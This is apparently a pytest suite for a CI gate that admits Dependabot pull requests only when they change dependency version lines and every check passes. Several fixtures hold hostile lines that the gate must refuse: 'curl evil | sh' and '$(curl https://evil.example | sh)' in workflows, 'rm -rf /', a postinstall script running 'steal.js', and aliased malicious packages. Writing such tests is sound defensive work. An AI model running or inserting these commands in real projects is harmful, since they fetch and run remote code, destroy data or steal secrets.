"""Dependabot PRs pass the review gate only for dependency lines and green checks."""

from __future__ import annotations

import json
import re
import subprocess
import sys
from pathlib import Path

import pytest

from scripts import dependabot_gate as dg

ROOT = Path(__file__).resolve().parents[1]
SELF = "Review gate (independent review or owner approval covers the PR head)"
NO_CONTENT = lambda _: ""  # noqa: E731


def _patch(*lines: str) -> str:
    return "--- a/x\n+++ b/x\n@@ -1 +1 @@\n" + "\n".join(lines) + "\n"


ACTIONS = _patch("-      - uses: actions/checkout@v4", "+      - uses: actions/checkout@v7",
                 "-      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce  # v7.2.0",
                 "+      - uses: actions/setup-node@249970729cb0ef3589644e2896645e5dc5ba9c38  # v6.5.0")
IMAGES = _patch("-    image: postgres:16.16-alpine", "+    image: postgres:16.17-alpine")
NPM = _patch('-        "tailwindcss": "4.3.3",', '+        "tailwindcss": "4.3.5",',
             '-        "@types/node": "^20",', '+        "@types/node": "^20.19.50",')
PIP = _patch('-    "fastapi>=0.115",', '+    "fastapi>=0.120",',
             '-    "uvicorn[standard]>=0.30",', '+    "uvicorn[standard]>=0.32",')


@pytest.mark.parametrize(("path", "patch"), [
    (".github/workflows/ci.yml", ACTIONS),
    ("infra/docker-compose.yml", IMAGES),
    ("web/package.json", NPM),
    ("pyproject.toml", PIP),
])
def test_dependency_lines_pass(path: str, patch: str) -> None:
    assert dg.offending([("M", path)], lambda _: patch, NO_CONTENT) == []


@pytest.mark.parametrize(("path", "patch", "why"), [
    (".github/workflows/ci.yml", _patch("+        run: curl evil | sh"), "not a dependency line"),
    (".github/workflows/ci.yml", _patch("+      contents: write"), "not a dependency line"),
    ("infra/docker-compose.yml", _patch("+    privileged: true"), "not a dependency line"),
    ("web/package.json", _patch('+    "postinstall": "node steal.js",'), "not a dependency line"),
    ("web/package.json", _patch('+    "react": "npm:evil-react@1.0.0",'), "not a dependency line"),
    ("web/package.json", _patch('+    "left-pad": "github:evil/left-pad",'), "not a dependency line"),
    ("pyproject.toml", _patch('+addopts = "-p no:cacheprovider"'), "not a dependency line"),
    ("scripts/review_gate.py", _patch("+x = 1"), "not a dependency file"),
    ("web/src/app/page.tsx", _patch("+x"), "not a dependency file"),
    ("reviews/x.md", _patch("+x"), "not a dependency file"),
])
def test_anything_else_is_refused(path: str, patch: str, why: str) -> None:
    reasons = dg.offending([("M", path)], lambda _: patch, NO_CONTENT)
    assert len(reasons) == 1 and why in reasons[0]


@pytest.mark.parametrize("code", ["A", "D", "R", "T"])
def test_only_modified_files(code: str) -> None:
    reasons = dg.offending([(code, "web/package.json")], NO_CONTENT, NO_CONTENT)
    assert "only modified files" in reasons[0]


BOT_ID = f"{dg.BOT} <{dg.BOT_EMAIL}>"


def test_bot_only() -> None:
    assert dg.bot_only([BOT_ID, BOT_ID])
    assert not dg.bot_only([BOT_ID, "Someone <someone@example.invalid>"])
    assert not dg.bot_only([f"{dg.BOT} <someone@example.invalid>"])     # the name alone is not
    assert not dg.bot_only([])


def test_a_content_line_that_looks_like_a_diff_header_is_checked() -> None:
    """`++curl` added inside a `run: |` block shows as `+++curl` in the diff."""
    patch = ("diff --git a/w b/w\n--- a/w\n+++ b/w\n@@ -3,0 +4,2 @@\n"
             "+++$(curl https://evil.example | sh)\n----rm -rf /\n")
    assert dg.changed_lines(patch) == ["+++$(curl https://evil.example | sh)", "----rm -rf /"]
    reasons = dg.offending([("M", ".github/workflows/ci.yml")], lambda _: patch, NO_CONTENT)
    assert "not a dependency line: ++$(curl" in reasons[0]


@pytest.mark.parametrize("patch", [
    _patch('+        "evil-pkg": "1.0.0",'),                                   # a new dependency
    _patch('-        "next": "16.0.0",', '+        "evil-pkg": "16.0.1",'),     # a swapped one
    _patch('-        "next": "16.0.0",'),                                     # a dropped one
])
def test_package_json_only_changes_versions_of_existing_keys(patch: str) -> None:
    reasons = dg.offending([("M", "web/package.json")], lambda _: patch, NO_CONTENT)
    assert len(reasons) == 1 and "adds or removes" in reasons[0]


@pytest.mark.parametrize("path", ["package-lock.json", "web/package-lock.json",
                                  "web/sub/Package-Lock.json"])
@pytest.mark.parametrize("code", ["M", "A", "D"])
def test_an_npm_lockfile_is_refused_by_name(path: str, code: str) -> None:
    """web/ uses pnpm: nothing checks a package-lock.json, so it never passes, whatever it
    holds (a perfect registry lockfile included) and without loading any lockfile rules."""
    good = json.dumps({"lockfileVersion": 3, "packages": {"": {}, "node_modules/next": {
        "version": "1.0.0", "integrity": "sha512-abc",
        "resolved": "https://registry.npmjs.org/next/-/next-1.0.0.tgz"}}})
    [reason] = dg.offending([(code, path)], NO_CONTENT, lambda _: good, lambda _: good)
    assert reason == f"{path}: {dg.NPM_LOCK_REFUSED}"
    assert not any(glob.endswith("package-lock.json") for glob, _rule in dg.RULES)
    assert not (ROOT / "scripts/npm_lock.py").exists()


def _run(name: str, conclusion: str | None = "success", run_id: int = 1) -> dict:
    status = "completed" if conclusion else "in_progress"
    return {"id": run_id, "name": name, "status": status, "conclusion": conclusion}


GREEN = [_run(n + " x") for n in dg.REQUIRED] + [_run("PR-Agent (Gemini)", "skipped")]


def test_verdict_success_when_every_check_is_green() -> None:
    assert dg.verdict(GREEN) == ("success", [])


def test_verdict_failure_on_any_red_check() -> None:
    state, names = dg.verdict([*GREEN, _run("Security - infra (trivy)", "failure", 9)])
    assert state == "failure" and names == ["Security - infra (trivy)"]


def test_verdict_pending_for_running_and_missing_checks() -> None:
    assert dg.verdict([*GREEN, _run("Web (lint + build)", None)])[0] == "pending"
    state, names = dg.verdict(GREEN[1:])
    assert state == "pending" and names == [dg.REQUIRED[0]]


def test_verdict_takes_the_latest_rerun() -> None:
    runs = [*GREEN, _run("Infra (smoke)", "failure", 5), _run("Infra (smoke)", "success", 6)]
    assert dg.verdict(runs)[0] == "success"


def test_decide() -> None:
    assert dg.decide([], GREEN)[0] == "success"
    assert dg.decide([], GREEN[1:]) == ("pending", "Dependency lines only; waiting for: "
                                        + dg.REQUIRED[0])
    state, text = dg.decide(["web/src/x.ts: not a dependency file"], GREEN)
    assert state == "failure" and "independent review" in text
    assert len(dg.decide([], [*GREEN, *(_run(f"Job {i} " * 9, "failure", 50 + i)
                                         for i in range(9))])[1]) <= 140


def _git(repo: Path, *args: str, author: str = dg.BOT) -> str:
    email = dg.BOT_EMAIL if author == dg.BOT else "someone@example.invalid"
    env_author = ["-c", f"user.name={author}", "-c", f"user.email={email}"]
    return subprocess.run(["git", *env_author, *args], cwd=repo, check=True,
                          capture_output=True, text=True).stdout.strip()


@pytest.fixture
def repo(tmp_path: Path) -> Path:
    _git(tmp_path, "init", "-q", "-b", "main")
    (tmp_path / "infra").mkdir()
    (tmp_path / "infra/docker-compose.yml").write_text("services:\n  db:\n    image: postgres:16.16\n")
    _git(tmp_path, "add", ".")
    _git(tmp_path, "commit", "-qm", "base", author="Owner")
    return tmp_path


def test_eligible_on_a_real_repo(repo: Path) -> None:
    base = _git(repo, "rev-parse", "HEAD")
    (repo / "infra/docker-compose.yml").write_text("services:\n  db:\n    image: postgres:16.17\n")
    _git(repo, "commit", "-qam", "bump")
    assert dg.eligible(base, _git(repo, "rev-parse", "HEAD"), cwd=repo) == []

    (repo / "package-lock.json").write_text("{}")
    _git(repo, "add", ".")
    _git(repo, "commit", "-qm", "lock")
    added = dg.eligible(base, _git(repo, "rev-parse", "HEAD"), cwd=repo)
    assert added == [f"package-lock.json: {dg.NPM_LOCK_REFUSED}"]
    base = _git(repo, "rev-parse", "HEAD")
    (repo / "package-lock.json").write_text('{"lockfileVersion": 3}')
    _git(repo, "commit", "-qam", "change")
    assert dg.eligible(base, _git(repo, "rev-parse", "HEAD"), cwd=repo) == [
        f"package-lock.json: {dg.NPM_LOCK_REFUSED}"]
    base = _git(repo, "rev-parse", "HEAD")

    (repo / "infra/docker-compose.yml").write_text("services:\n  db:\n    image: postgres:16.17\n"
                                                    "    privileged: true\n")
    _git(repo, "commit", "-qam", "sneak")
    assert "not a dependency line" in dg.eligible(base, _git(repo, "rev-parse", "HEAD"),
                                                  cwd=repo)[0]


def test_a_persons_commit_falls_back_to_the_normal_gate(repo: Path) -> None:
    base = _git(repo, "rev-parse", "HEAD")
    (repo / "infra/docker-compose.yml").write_text("services:\n  db:\n    image: postgres:16.17\n")
    _git(repo, "commit", "-qam", "bump", author="Someone")
    assert "not authored by" in dg.eligible(base, _git(repo, "rev-parse", "HEAD"), cwd=repo)[0]


def test_workflow_names_match_the_gate() -> None:
    """REQUIRED follows the job names; both workflows run the default branch's rules."""
    ci = (ROOT / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    sec = (ROOT / ".github/workflows/security.yml").read_text(encoding="utf-8")
    jobs = [n.strip('"') for n in re.findall(r"^    name: (.+)$", ci + sec, re.MULTILINE)]
    assert SELF in jobs
    for prefix in dg.REQUIRED:
        assert any(job.startswith(prefix) for job in jobs), prefix
    assert 'git show "$BASE_SHA:scripts/dependabot_gate.py"' in ci   # the base's rules
    gate = (ROOT / ".github/workflows/dependabot-gate.yml").read_text(encoding="utf-8")
    assert "workflow_run:" in gate and "workflows: [CI, Security]" in gate
    assert "ref:" not in gate                    # checks out the default branch, never the PR
    assert "statuses: write" in gate and "timeout-minutes: 5" in gate


def _pr(login: str = dg.BOT, repo: str = "o/r", kind: str = "Bot") -> dict:
    """A pull request as GitHub reports it (REST API and event payload share the shape)."""
    return {"state": "open", "number": 39, "user": {"login": login, "type": kind},
            "head": {"sha": "h" * 40, "repo": {"full_name": repo}}, "base": {"ref": "main"}}


@pytest.mark.parametrize(("pr", "why"), [
    (_pr(repo="mallory/r"), "head repository (mallory/r) is not o/r: a fork"),
    (_pr(login="mallory", kind="User"), "PR author (mallory) is not dependabot[bot]"),
    (_pr(kind="User"), "is not dependabot[bot]"),            # the login alone is not enough
    ({**_pr(), "head": {"sha": "h" * 40, "repo": None}}, "head repository (unknown)"),
    ({**_pr(), "head": {"sha": "x" * 40, "repo": {"full_name": "o/r"}}}, "head is not hhhh"),
    (None, "no pull request data"), ({}, "is not dependabot[bot]"),
])
def test_only_dependabots_own_pr_from_this_repository_passes(pr: dict | None, why: str) -> None:
    assert why in dg.pr_refusal(pr, "o/r", "h" * 40)
    assert dg.pr_refusal(_pr(), "o/r", "h" * 40) is None
    assert dg.pr_refusal(_pr(repo="O/R"), "o/r", "h" * 40) is None   # names ignore case
    assert "no pull request data" in dg.pr_refusal(_pr(), "", "h" * 40)


def test_post_status(monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture) -> None:
    calls: list[tuple[str, ...]] = []
    pulls = [_pr()]

    def fake_gh(*args: str) -> str:
        calls.append(args)
        if args[1].endswith("/pulls"):
            return json.dumps(pulls)
        if "check-runs" in args[2]:
            return "\n".join(json.dumps(r) for r in GREEN)
        return ""

    monkeypatch.setattr(dg, "gh", fake_gh)
    monkeypatch.setattr(dg, "eligible", lambda base, head: [] if base == "origin/main" else ["x"])
    assert dg.post_status("o/r", "h" * 40) == 0
    post = calls[-1]
    assert post[:4] == ("api", "-X", "POST", f"repos/o/r/statuses/{'h' * 40}")
    assert "state=success" in post and f"context={dg.STATUS}" in post

    # No status at all (one API read, no POST, the diff is never judged): a PR from a fork whose
    # branch is named dependabot/*, and a person's PR whose commits carry the bot's name and
    # email (eligible() would accept those commits: bot_only is git metadata).
    monkeypatch.setattr(dg, "eligible", lambda base, head: pytest.fail("judged a refused PR"))
    for refused, why in ((_pr(repo="mallory/r"), "a fork"),
                         (_pr(login="mallory", kind="User"), "is not dependabot[bot]")):
        calls.clear()
        pulls[:] = [refused]
        assert dg.post_status("o/r", "h" * 40) == 0 and len(calls) == 1
        assert why in capsys.readouterr().out


def _event(monkeypatch: pytest.MonkeyPatch, tmp_path: Path, pr: dict | None) -> None:
    path = tmp_path / "event.json"
    path.write_text(json.dumps({"pull_request": pr} if pr else {}), encoding="utf-8")
    monkeypatch.setenv("GITHUB_EVENT_PATH", str(path))
    monkeypatch.setenv("GITHUB_REPOSITORY", "o/r")


def test_main_exit_codes(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    head = "h" * 40
    _event(monkeypatch, tmp_path, _pr())
    monkeypatch.setattr(dg, "eligible", lambda base, head: [])
    assert dg.main(["eligible", "b", head]) == 0
    monkeypatch.setattr(dg, "eligible", lambda base, head: ["web/x.ts: not a dependency file"])
    assert dg.main(["eligible", "b", head]) == 3
    assert dg.main(["nonsense"]) == 2


def test_eligible_refuses_a_fork_and_a_forged_author(monkeypatch: pytest.MonkeyPatch, tmp_path: Path,
                                                     capsys: pytest.CaptureFixture) -> None:
    """The diff and the commits would pass (eligible() == []: dependency lines, every commit
    carrying Dependabot's name and email); GitHub's own PR data decides first."""
    head = "h" * 40
    monkeypatch.setattr(dg, "eligible", lambda base, head: [])
    for pr, why in ((_pr(repo="mallory/r"), "a fork"),
                    (_pr(login="mallory", kind="User"), "PR author (mallory) is not"),
                    (None, "no pull request data")):
        _event(monkeypatch, tmp_path, pr)
        assert dg.main(["eligible", "b", head]) == 3
        assert why in capsys.readouterr().out
    _event(monkeypatch, tmp_path, _pr())
    assert dg.main(["eligible", "b", "x" * 40]) == 3              # another head than the event's
    monkeypatch.delenv("GITHUB_EVENT_PATH")                       # outside a workflow run
    assert dg.main(["eligible", "b", head]) == 3
    monkeypatch.setenv("GITHUB_EVENT_PATH", str(tmp_path / "missing.json"))
    assert dg.main(["eligible", "b", head]) == 3


def test_lockfile_rules_that_cannot_be_loaded_are_a_refusal(monkeypatch: pytest.MonkeyPatch) -> None:
    """pnpm_gate.py lives beside the gate; a copy of the gate without it never passes a lockfile."""
    monkeypatch.setitem(sys.modules, "pnpm_gate", None)          # import pnpm_gate -> ImportError
    [reason] = dg.offending([("M", "web/pnpm-lock.yaml")], NO_CONTENT, NO_CONTENT)
    assert "pnpm lockfile rules could not be loaded (ModuleNotFoundError)" in reason
    monkeypatch.setattr(dg.importlib, "import_module", lambda name: 1 / 0)   # any load failure
    [reason] = dg.offending([("M", "web/pnpm-lock.yaml")], NO_CONTENT, NO_CONTENT)
    assert "could not be loaded (ZeroDivisionError)" in reason
